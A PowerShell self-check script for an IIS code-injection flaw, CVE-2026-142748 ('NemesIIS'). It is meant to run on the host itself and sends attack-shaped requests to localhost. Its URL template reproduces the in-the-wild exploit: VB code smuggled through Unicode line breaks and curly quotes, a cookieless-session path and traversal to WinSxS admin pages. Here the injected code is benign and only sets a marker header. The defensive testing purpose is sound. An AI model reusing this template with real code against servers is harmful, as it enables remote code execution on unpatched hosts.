<#
.SYNOPSIS
  NemesIIS (CVE-2026-142748) susceptibility check. Run ON the IIS host, e.g. via
  SSM AWS-RunPowerShellScript. Windows PowerShell 5.1 compatible.

.NOTES
  Author: Zeev Glozman

.DESCRIPTION
  Sends the request shape seen in in-the-wild NemesIIS scanning (December 2026)
  to the local IIS root application, with a BENIGN payload: the injected static
  constructor only sets a response header carrying a random token and ends the
  response. The script makes no other changes, but it isn't side-effect free:

    * Talks to 127.0.0.1, so the WAF is not in the path. This tests the host,
      not the WAF.
    * Discovers the real WinSxS aspnet_webadmin folders on this host, so a 404
      can't be mistaken for "patched": every candidate path is known to exist.
    * Stops at the first try that executes.
    * On a vulnerable host the probe compiles ONE App_Web_*.dll into Temporary
      ASP.NET Files\root (the "ZeevEgg"). The script reports its path. It does not
      delete it, in case the host is under forensic hold.
    * Requests are identifiable in IIS logs by UA "NemesIIS-SelfCheck/1.0".

  Verdicts:
    VULNERABLE      the marker header came back, so injected code ran
    NOT_VULNERABLE  every existing gadget path was tried and none executed
    NO_GADGET       no aspnet_webadmin pages in WinSxS, so this request shape
                    can't work; patch anyway
    ERROR           the local site could not be reached (check -Port/-HostHeader)

.PARAMETER Port       Local HTTP port of the site serving the root app (default 80).
.PARAMETER HostHeader Host header to send (default localhost).
.PARAMETER MaxTries   Maximum gadget paths to try (default 6).
.PARAMETER DryRun     Print the requests that would be sent, without sending them.
#>
param(
  [int]$Port = 80,
  [string]$HostHeader = 'localhost',
  [int]$MaxTries = 6,
  [switch]$DryRun
)
$ErrorActionPreference = 'Stop'
$UA = 'NemesIIS-SelfCheck/1.0'
$started = Get-Date

function Out-Line($k, $v) { Write-Output ("{0,-14} {1}" -f $k, $v) }

# --- Host facts ------------------------------------------------------------
$sysWeb = "$env:windir\Microsoft.NET\Framework64\v4.0.30319\System.Web.dll"
Out-Line 'host' $env:COMPUTERNAME
Out-Line 'System.Web' ((Get-Item $sysWeb).VersionInfo.FileVersion)
$rel = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full' -ErrorAction SilentlyContinue).Release
Out-Line 'NDP release' $rel

# --- Gadget discovery: real WinSxS aspnet_webadmin pages --------------------
# The attacker's request needs the page path to resolve to a real .aspx file.
# Successes in the wild used x86_netfx4-aspnet_webadmin[_wizard]_..., so try
# x86 first.
$cands = @()
Get-ChildItem "$env:windir\WinSxS" -Directory -Filter '*_netfx4-aspnet_webadmin*' -ErrorAction SilentlyContinue |
  Sort-Object @{ e = { if ($_.Name -like 'x86_*') { 0 } else { 1 } } }, Name -Descending:$false |
  ForEach-Object {
    foreach ($f in 'default.aspx', 'wizard.aspx') {
      if (Test-Path -LiteralPath (Join-Path $_.FullName $f)) {
        $cands += [pscustomobject]@{ Dir = $_.Name; File = $f }
      }
    }
  }
Out-Line 'gadgets' $cands.Count
if (-not $cands) { Out-Line 'VERDICT' 'NO_GADGET'; return }

# --- Request template (the in-the-wild shape) --------------------------------
# %E2%80%A8 = U+2028 (VB line break), %E2%80%9C/%E2%80%9D = curly quotes
# (VB string delimiters), (X(A)) = cookieless-session path segment.
$tpl = '/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8' +
       'Dim%20r=HttpContext.Current.Response%E2%80%A8r.Headers(%E2%80%9CX-ZeevEgg%E2%80%9D)=%E2%80%9C{TOKEN}%E2%80%9D%E2%80%A8' +
       'r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf%E2%80%A8' +
       "'/...//...//...//...//...//...//...//.../Windows/WinSxS/{DIR}/{FILE}/ssssssssssssssssssssssssssssssssssssssssss/.." +
       '?\..\..\..\..\..\..\..\..\..\..\..\..\..\..?x'

function Send-Raw([string]$path) {
  $req = "GET $path HTTP/1.1`r`nHost: $HostHeader`r`nUser-Agent: $UA`r`nAccept: */*`r`nConnection: close`r`n`r`n"
  $c = New-Object System.Net.Sockets.TcpClient
  $c.ReceiveTimeout = 60000; $c.SendTimeout = 15000
  $c.Connect('127.0.0.1', $Port)
  try {
    $s = $c.GetStream()
    $b = [Text.Encoding]::ASCII.GetBytes($req)
    $s.Write($b, 0, $b.Length)
    $ms = New-Object System.IO.MemoryStream
    $buf = New-Object byte[] 8192
    while (($n = $s.Read($buf, 0, $buf.Length)) -gt 0) { $ms.Write($buf, 0, $n); if ($ms.Length -gt 262144) { break } }
    return [Text.Encoding]::ASCII.GetString($ms.ToArray())
  } finally { $c.Close() }
}

# Sanity: can we reach the site at all?
if (-not $DryRun) {
  try { $r0 = Send-Raw '/'; Out-Line 'GET /' (($r0 -split "`r`n")[0]) }
  catch { Out-Line 'VERDICT' "ERROR cannot reach 127.0.0.1:$Port ($($_.Exception.Message))"; return }
}

$verdict = 'NOT_VULNERABLE'; $hitToken = $null; $tries = 0
foreach ($g in $cands) {
  if ($tries -ge $MaxTries) { break }
  $tries++
  $token = -join ((97..122) | Get-Random -Count 12 | ForEach-Object { [char]$_ })
  $path = $tpl.Replace('{TOKEN}', $token).Replace('{DIR}', $g.Dir).Replace('{FILE}', $g.File)
  if ($DryRun) { Out-Line "try $tries" "$($g.Dir)/$($g.File)"; Write-Output "  GET $path"; continue }
  try { $resp = Send-Raw $path } catch { Out-Line "try $tries" "$($g.Dir)/$($g.File) -> socket error $($_.Exception.Message)"; continue }
  $head = ($resp -split "`r`n`r`n", 2)[0]
  $status = ($head -split "`r`n")[0]
  $hit = $head -match "(?im)^X-ZeevEgg:\s*$token\s*$"
  Out-Line "try $tries" ("{0}/{1} -> {2}{3}" -f $g.Dir, $g.File, $status, $(if ($hit) { '  [MARKER RETURNED]' } else { '' }))
  if ($hit) { $verdict = 'VULNERABLE'; $hitToken = $token; break }
}
if ($DryRun) { Out-Line 'VERDICT' 'DRY_RUN'; return }
if ($tries -lt $cands.Count -and $verdict -ne 'VULNERABLE') { $verdict = "NOT_VULNERABLE (tried $tries of $($cands.Count) gadgets; raise -MaxTries to try all)" }

# --- Artifact left behind (vulnerable hosts only) ----------------------------
if ($hitToken) {
  foreach ($fw in 'Framework64', 'Framework') {
    $tmp = "$env:windir\Microsoft.NET\$fw\v4.0.30319\Temporary ASP.NET Files\root"
    if (-not (Test-Path $tmp)) { continue }
    Get-ChildItem $tmp -Recurse -File -Include *.compiled -ErrorAction SilentlyContinue |
      Where-Object { $_.LastWriteTime -ge $started.AddMinutes(-1) } |
      Where-Object { Select-String -LiteralPath $_.FullName -SimpleMatch $hitToken -Quiet } |
      ForEach-Object {
        Out-Line 'artifact' $_.FullName
        $asm = ([xml](Get-Content -LiteralPath $_.FullName -Raw)).preserve.assembly
        if ($asm) { Out-Line 'artifact' (Join-Path $_.DirectoryName "$asm.dll") }
      }
  }
}
Out-Line 'VERDICT' $verdict
